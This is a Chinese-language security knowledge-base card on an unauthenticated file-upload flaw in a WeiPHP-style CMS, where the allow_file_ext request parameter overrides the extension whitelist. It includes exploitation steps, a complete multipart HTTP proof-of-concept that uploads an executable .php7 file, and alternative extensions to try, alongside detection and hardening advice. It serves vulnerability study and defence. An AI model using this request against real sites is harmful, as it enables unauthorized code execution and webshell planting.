---
id: web-generic-file-upload-allow-ext-request-parameter-overrides-check-rule
title: 上传校验规则由请求参数指定：allow_file_ext 覆盖允许后缀，未鉴权 upload_root 接口直接落地可执行脚本
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-allow-ext-parameter-overrides-check-rule
tags:
- php
- file-upload
- parameter-tampering
- whitelist-bypass
- unauth
- webshell
- weiphp
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1254
  verified_at: '2026-12-14T14:32:11+08:00'
  notes: 已对照原文核对：allow_file_ext 覆盖 checkRule、upload_root 未鉴权、.php7 落地回显与原文及截图一致；原文未给受影响版本，已清空版本字段。
url: /docs/web/generic/file-upload/web-generic-file-upload-allow-ext-request-parameter-overrides-check-rule/
draft: false
kb_aliases:
- allow_file_ext 参数
- allow_file_maxsize 参数
- 客户端可控上传白名单
- upload_root 未鉴权上传
- WeiPHP 上传 getshell
- 上传检查规则参数注入
---

## 一句话结论

上传接口把「允许的扩展名」直接从请求参数 `allow_file_ext` 读入并覆盖校验规则（`$checkRule['ext'] = $allowExt`），攻击者提交 `allow_file_ext=php7` 并上传 `a.php7`，配合未登录即可调用的 `home/file/upload_root` 上传接口，文件以 `.php7` 原样保存到 Web 目录，响应 JSON 回显保存路径，访问即执行。

## 原理

- **校验规则来自客户端**：源码中 `$allowExt = input('allow_file_ext', '')`，只要非空就执行 `$checkRule['ext'] = $allowExt`；`allow_file_maxsize` 同样可以覆盖 `$checkRule['size']`。白名单由请求参数决定，等于没有白名单。
- **未鉴权入口**：`public/index.php/home/file/upload_root` 路由可直接从前台调用，无需登录；上传成功的 JSON 响应包含 `savename`、`ext`、`url`、`rootPath` 等字段，攻击者无需猜路径。
- **后缀可执行性**：把允许后缀设为服务器会交给 PHP 解析的后缀（原文环境为 `.php7`），上传同名后缀文件即可执行；即使目标只解析 `.php`，也可以把 `allow_file_ext` 设为 `php` 直接上传（取决于默认规则是否允许）。
- **为什么成立**：上传校验的「配置」与「数据」没有分离，`input()` 读取的是攻击者完全可控的请求参数，校验器按攻击者给的白名单放行，安全边界被绕过。

## 触发条件

- 目标为 WeiPHP 5.0 一类 CMS，上传方法存在 `input('allow_file_ext')` 覆盖 `checkRule` 的逻辑（原文截图确认）。
- `home/file/upload_root` 上传路由可达且无登录校验。
- 上传目录位于 Web 根内，且服务器会把所选后缀交给 PHP 解析（原文环境 `.php7` 可执行）。
- 上传目录可写。

## 利用步骤

1. 访问/探测 `public/index.php/home/file/upload_root` 确认接口存在且不需要登录。
2. 用 multipart 表单上传：文件字段名为 `download`（文件名 `a.php7`，内容为 PHP 代码），同时附带 `allow_file_ext=php7`、`name`、`type`、`size` 等上传器标准字段。
3. 从响应 JSON 的 `savename`/`url` 取保存路径。
4. 访问该路径执行 PHP 代码（原文页面回显 flag）。

## PoC

```http
POST /public/index.php/home/file/upload_root HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----boundary

------boundary
Content-Disposition: form-data; name="id"

__WE_PHP_0
------boundary
Content-Disposition: form-data; name="name"

a.png
------boundary
Content-Disposition: form-data; name="allow_file_ext"

php7
------boundary
Content-Disposition: form-data; name="type"

image/png
------boundary
Content-Disposition: form-data; name="size"

129
------boundary
Content-Disposition: form-data; name="download"; filename="a.php7"
Content-Type: application/octet-stream

<?php /* 任意 PHP 代码 */ ?>
------boundary--
```

响应 JSON 含 `"ext":"php7"`、`"savename":"5db...php7"`、`"url":"/uploads/download/20191027/5db...php7"` 等字段，访问该 URL 即执行。`id`/`name`/`type`/`size` 为上传器标准字段，起决定作用的是 `allow_file_ext`。

## 变体与关联

- 变体：`allow_file_maxsize` 可同时覆盖大小限制；`allow_file_ext` 可试 `php`、`php5`、`phtml` 等服务器可解析后缀。
- 关联：同一 CMS 同一上传入口的另一类漏洞——默认黑名单只 ban `php`、用 `phtml`/末尾空格绕过：[[web-generic-file-upload-weiphp5-file-upload-root-noauth-extension-bypass]]（根因不同：本卡是「校验规则参数可控」，该卡是「黑名单不完整」；入口与 PoC 字段不同）。
- 关联：同类「请求参数决定扩展名白名单」模式 [[web-generic-file-upload-upload-allow-param-whitelist-bypass]]（该卡需登录后台、参数为 `allow`；本卡入口未鉴权、参数为 `allow_file_ext`，且额外有 `allow_file_maxsize`）。
- 关联：通用「客户端可控校验参数」类问题：上传类型/MIME 字段信任 [[web-generic-file-upload-beescms-admin-upload-content-type-trust]]。
- 边界：接口增加登录/权限校验；上传校验规则改为服务端常量且忽略同名请求参数；上传目录禁止脚本执行。

## 检测与防御

- 检测：上传请求中出现 `allow_file_ext`、`allow_file_maxsize` 等本应服务端配置的参数；上传文件名后缀与声明 MIME 不一致；上传目录出现 `.php7`/`.phtml` 等可执行后缀。
- 防御：校验规则全部服务端硬编码，忽略客户端传入的同名参数；扩展名白名单只允许图片类型并校验魔数；上传接口加登录与权限校验；上传目录 `php_admin_flag engine off`/`RemoveHandler` 禁止脚本执行；升级 CMS。
